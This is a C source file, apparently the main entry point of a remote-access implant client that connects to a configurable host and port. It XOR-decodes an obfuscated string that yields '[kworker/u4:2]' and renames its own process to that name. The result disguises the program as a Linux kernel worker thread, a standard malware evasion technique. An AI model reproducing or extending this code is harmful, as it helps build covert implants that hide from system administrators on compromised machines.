#include "../include/platform.h"
#include "../include/crypto.h"
#include "../include/config.h"
#include "client/client.h"
#include <stdio.h>
#include <stdlib.h>

int main(int argc, char *argv[])
{
    const char *host = DEFAULT_HOST;
    uint16_t port = DEFAULT_PORT;

    /* Dışarıdan IP ve port girilirse onları kullan (örn: ./client 192.168.1.10 8080) */
    if (argc > 1) {
        host = argv[1];
    }
    if (argc > 2) {
        port = (uint16_t)atoi(argv[2]);
    }

    if (platform_init() != 0) {
        return 1;
    }

    /* İsim maskeleme — platform başlatıldıktan SONRA çalışmalı */
    char mask_name[] = { 0xf1, 0xc1, 0xdd, 0xc5, 0xd8, 0xc1, 0xcf,
                         0xd8, 0x85, 0xdf, 0x9e, 0x90, 0x98, 0xf7, 0xaa };
    crypto_xor_string(mask_name, sizeof(mask_name), 0xAA);
    platform_mask_process(argc, argv, mask_name);

    LOG_INFO("v%s baslatiliyor... (Hedef: %s:%d)", VERSION_STRING, host, port);

    start_client(host, port);

    platform_cleanup();
    return 0;
}
